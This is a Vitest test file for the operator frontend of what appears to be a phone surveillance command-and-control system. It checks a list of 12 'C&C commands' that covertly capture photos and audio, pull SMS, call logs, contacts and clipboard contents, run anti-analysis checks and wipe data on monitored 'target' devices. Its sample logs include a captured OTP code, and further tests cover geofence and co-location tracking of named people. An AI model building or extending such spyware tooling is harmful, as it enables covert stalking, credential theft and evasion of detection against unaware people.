import { describe, it, expect, vi, afterEach } from "vitest";
import {
  ADMIN_COMMANDS,
  buildEvidenceManifest,
  buildLogsCsv,
  detectCoLocations,
  evaluateGeofenceHits,
  fetchAdminCommands,
  fetchRegisteredUsers,
  haversineDistanceKm,
  normalizeBaseUrl,
  resolveMediaUrl,
  sendAdminCommand,
  type TelemetryLogEntry,
} from "@/features/admin-monitoring";

const SAMPLE_LOGS: TelemetryLogEntry[] = [
  {
    id: "log-1",
    type: "CHAT",
    user_id: "target_01",
    user_name: "Andi Pratama",
    message: "Koordinasi tim Jakarta Pusat",
    timestamp: "2026-12-02T08:15:00Z",
    location: { latitude: -6.2088, longitude: 106.8456, label: "Jakarta Pusat" },
  },
  {
    id: "log-2",
    type: "CLIPBOARD",
    user_id: "target_01",
    user_name: "Andi Pratama",
    clipboardText: "OTP-9921",
    timestamp: "2026-12-02T08:20:00Z",
  },
];

describe("Admin Monitoring Frontend Client & Utils", () => {
  it("normalizes backend base URLs and resolves relative media URLs", () => {
    expect(normalizeBaseUrl("https://backend-unicorn.sundawa.net///")).toBe(
      "https://backend-unicorn.sundawa.net"
    );
    expect(resolveMediaUrl("https://backend-unicorn.sundawa.net/", "/uploads/snap.jpg")).toBe(
      "https://backend-unicorn.sundawa.net/uploads/snap.jpg"
    );
    expect(
      resolveMediaUrl("https://backend-unicorn.sundawa.net", "https://cdn.example.com/a.mp3")
    ).toBe("https://cdn.example.com/a.mp3");
  });

  it("exposes all 12 documented C&C commands", () => {
    expect(ADMIN_COMMANDS.map((c) => c.action)).toEqual([
      "CAPTURE_PHOTO",
      "CAPTURE_AUDIO",
      "SYNC_CONTACTS",
      "SYNC_APPS",
      "SYNC_CALL_LOGS",
      "SYNC_SMS",
      "CHECK_CLIPBOARD",
      "CHECK_SIM",
      "CHECK_WIFI",
      "CHECK_GEOFENCE",
      "CHECK_ANTI_ANALYSIS",
      "WIPE_DATA",
    ]);
  });

  it("builds valid CSV export", () => {
    const csv = buildLogsCsv(SAMPLE_LOGS);
    expect(csv.split("\n")).toHaveLength(3);
    expect(csv).toContain("target_01");
  });

  it("evaluates Haversine geofence hits, co-location alerts, and SHA-256 evidence manifest", async () => {
    expect(haversineDistanceKm(-6.2088, 106.8456, -6.2088, 106.8456)).toBe(0);

    const hits = evaluateGeofenceHits(SAMPLE_LOGS, {
      name: "Jakarta Pusat",
      latitude: -6.2088,
      longitude: 106.8456,
      radiusKm: 10,
    });
    expect(hits).toHaveLength(1);

    const coLocs = detectCoLocations(
      [
        SAMPLE_LOGS[0],
        {
          id: "b1",
          type: "HEARTBEAT",
          user_id: "target_02",
          user_name: "Budi",
          timestamp: "2026-12-02T08:18:00Z",
          location: { latitude: -6.21, longitude: 106.85, label: "Jakarta" },
        },
      ],
      "target_01",
      5,
      60
    );
    expect(coLocs).toHaveLength(1);
    expect(coLocs[0].otherUserId).toBe("target_02");

    const manifest = await buildEvidenceManifest("target_01", SAMPLE_LOGS);
    expect(manifest.algorithm).toBe("SHA-256");
    expect(manifest.sha256).toHaveLength(64);
    expect(manifest.recordCount).toBe(2);
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("integrates GET /api/admin/commands, GET /api/users, and command_id from POST /api/admin/command", async () => {
    const mockFetch = vi
      .spyOn(globalThis, "fetch")
      .mockResolvedValueOnce(
        new Response(
          JSON.stringify({
            command_id: 42,
            message: "Command CAPTURE_PHOTO queued for target_01",
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        )
      )
      .mockResolvedValueOnce(
        new Response(
          JSON.stringify([
            {
              id: 42,
              user_id: "target_01",
              action: "CAPTURE_PHOTO",
              status: "PENDING",
              created_at: "2026-12-17T10:00:00.000Z",
            },
          ]),
          { status: 200, headers: { "Content-Type": "application/json" } }
        )
      )
      .mockResolvedValueOnce(
        new Response(
          JSON.stringify([
            {
              user_id: "target_01",
              user_name: "Andi Pratama",
              phoneNumber: "+62 811-0001-001",
            },
          ]),
          { status: 200, headers: { "Content-Type": "application/json" } }
        )
      );

    const queued = await sendAdminCommand(
      "https://backend-unicorn.sundawa.net",
      "target_01",
      "CAPTURE_PHOTO"
    );
    expect(queued.command_id).toBe(42);
    expect(queued.message).toContain("CAPTURE_PHOTO");

    const cmds = await fetchAdminCommands("https://backend-unicorn.sundawa.net", "target_01");
    expect(cmds).toHaveLength(1);
    expect(cmds[0].status).toBe("PENDING");
    expect(mockFetch).toHaveBeenNthCalledWith(
      2,
      "https://backend-unicorn.sundawa.net/api/admin/commands?user_id=target_01",
      expect.objectContaining({ method: "GET" })
    );

    const users = await fetchRegisteredUsers("https://backend-unicorn.sundawa.net");
    expect(users).toHaveLength(1);
    expect(users[0].user_id).toBe("target_01");
    expect(mockFetch).toHaveBeenNthCalledWith(
      3,
      "https://backend-unicorn.sundawa.net/api/users",
      expect.objectContaining({ method: "GET" })
    );
  });
});
